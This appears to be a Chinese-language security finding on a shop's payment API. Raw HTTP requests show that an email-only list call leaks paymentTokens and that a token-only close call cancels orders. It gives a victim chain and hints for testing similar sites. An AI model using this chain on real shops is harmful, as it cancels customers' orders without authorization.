# PayPRM 支付状态机 refresh/close：paymentToken 单因子 = 零会话写操作

## 目标形态
- 自研代充 / 虚拟商品电商（Next.js App Router 前端 + 独立 API），Cloudflare 前置。
- 订单域四个端点构成一个以 `paymentToken` 为唯一凭据的状态机：

| 端点 | 鉴权 | 作用 |
|---|---|---|
| `POST /api/payment/create` | 无 | 建单，返回 `orderId` + `token`(paymentToken) + `realPrice` |
| `POST /api/payment/list` | 无（仅凭 email） | 列出该邮箱全部订单，**pending 单回显 paymentToken** |
| `POST /api/payment/refresh` | 无（仅凭 token） | 查询支付状态 |
| `POST /api/payment/close` | 无（仅凭 token） | **真实关单写操作** |

关键点：`refresh` / `close` 既不读 Cookie，也不要 `email` / `orderId`，请求体只有 `token` 一个字段 —— token 即 bearer。

## 前置条件
- 零账号、零 Cookie、零 Authorization，公网直连（Cloudflare 无需绕过）。
- 一个真实在售 `productId`（UUID，从商品页 / 前端 bundle 取）；仅用于自建自控单。
- `curl --noproxy '*'` 直连，桌面 UA，串行间隔 ≥5s（本站有边缘限速，并发易拿 403/429 假阴性）。

## 步骤 1：零鉴权建自控单，取 paymentToken
```
POST /api/payment/create HTTP/2
Host: <host>
Content-Type: application/json
User-Agent: Mozilla/5.0 ... Chrome/131.0.0.0 Safari/537.36

{"email":"<自控邮箱>","password":"<REDACTED>","productId":"<productId-uuid>","quantity":1,
 "checkoutRequestKey":"<随机uuid>","firstLoginNoticeAccepted":true}
```
→
```
HTTP/2 200, 127 bytes
{"success":true,"token":"<paymentToken>","orderId":"PayPrm2026...","realPrice":"12.00"}
```
（`create` 本身也是零鉴权，但这不是本条的主张；它只是取 token 的最短路径。）

## 步骤 2：refresh 基线（只带 token）
```
POST /api/payment/refresh HTTP/2
Content-Type: application/json

{"token":"<paymentToken>"}
```
→ `200, 74B {"success":true,"status":"active","message":"当前付款码仍可使用"}`

## 步骤 3：主判据 —— close 零鉴权写操作
```
POST /api/payment/close HTTP/2
Host: <host>
Content-Type: application/json
（无 Cookie / 无 Authorization / 无 email / 无 orderId）

{"token":"<paymentToken>"}
```
→ `200, 34B {"success":true,"status":"closed"}`

## 步骤 4：证明是真实状态迁移，不是回显
- 同一 token 再 `refresh` → `409, 78B {"success":false,"status":"closed","message":"当前订单不能继续付款"}`
- 同一 token 再 `close` → `409 {"success":false,"message":"当前订单不能关闭"}`

## 步骤 5：落库字段核对（list 零 Cookie 回读）
```
POST /api/payment/list HTTP/2
Content-Type: application/json

{"email":"<自控邮箱>","filter":"all"}
```
该单应变成：
```
status="closed"  closedAt="<ISO8601>"  paymentToken=null
canClose=false   fulfillmentStatus="cancelled"  paidAt=null
```
五个字段同时成立才判"真实写入"；只看 close 的 200 响应会被服务端空实现骗过。

> 字段名注意：原始记录中 `fulfillmentStatus` 被污染成 `fufile path validationllmentStatus`，`productId` 中间被插入垃圾串，均为文本污染，实际字段是 `fulfillmentStatus`，productId 是标准 UUID。

## 步骤 6：完整链（email → token → close）
1. 已知客户下单邮箱（页脚客服邮箱 / 通知邮件 / 客服对话）；
2. `POST /api/payment/list {"email":"<victim>","filter":"all"}` —— 零 Cookie，返回该邮箱全部订单；其中 `status=pending` / `pending_payment` 的单会**回显非空 `paymentToken`**；
3. 拿该 token 打 `POST /api/payment/close` → 受害者待付单被真实关闭（`closedAt` 落库、token 置空、`fulfillmentStatus=cancelled`）。

## 判据小结（必须三条齐）
- `close` 请求里**不存在任何会话载体**（无 Cookie、无 Authorization、无 CSRF token、无 email/orderId）；
- `close` 之后 `refresh` 由 200 变 409，且 `list` 中 `closedAt` / `paymentToken=null` / `canClose=false` / `fulfillmentStatus=cancelled` 同批出现；
- pending 单的 token 可由零鉴权 `list`（仅 email）取得。

## 边界与影响（别夸大）
- **不能**把订单推进到 `paid`，**不能**读取交付内容、**不能**产出兑换凭证 —— 因此定为业务完整性 / 未授权写操作（low），不是支付绕过。
- 一次 close 不可逆：受害者只能重新下单；对平台是订单流失 + 状态污染。
- 与 `payment/list → receipt` 那条（只读 IDOR + 付款凭证 PII）是**不同利用点**：本条是写，receipt 是读。

## 常见失败原因
- 走采集代理 / 改 UA → Cloudflare 质询，403 被误判"接口不可达"；必须 `--noproxy '*'` 直连。
- 用别人的真实 pending 单测试 → 授权边界问题，且真实客户可能根本没有待付单（本例受害者邮箱 `filter=pending` 为 0 单）。**只对自控单验证**，链的最后一跳按"token 即凭据"的等价性推断，不在他人单上执行。
- 只发 close 看 200 就收工 → 无法区分"真关单"与"接口只回 status 字符串"；必须补 refresh 409 + list 落库字段。
- 拿已 `closed` 或 `paid` 的 token 复测 → 恒 409，属正常，不是缺陷。
- 把 `receiptAccessToken` 当 `paymentToken` 用 → 作用域不同，refresh/close 不认。

## 同族复用提示
同类自研代充 / 发卡站（Next.js + `/api/payment/*` 或 `/api/checkout/*`）优先测这对端点：
`create` 拿 token → `refresh` 看状态语义 → `close`/`cancel` 看是否只认 token。
判据始终是"写后回读落库字段"，不要停在响应码。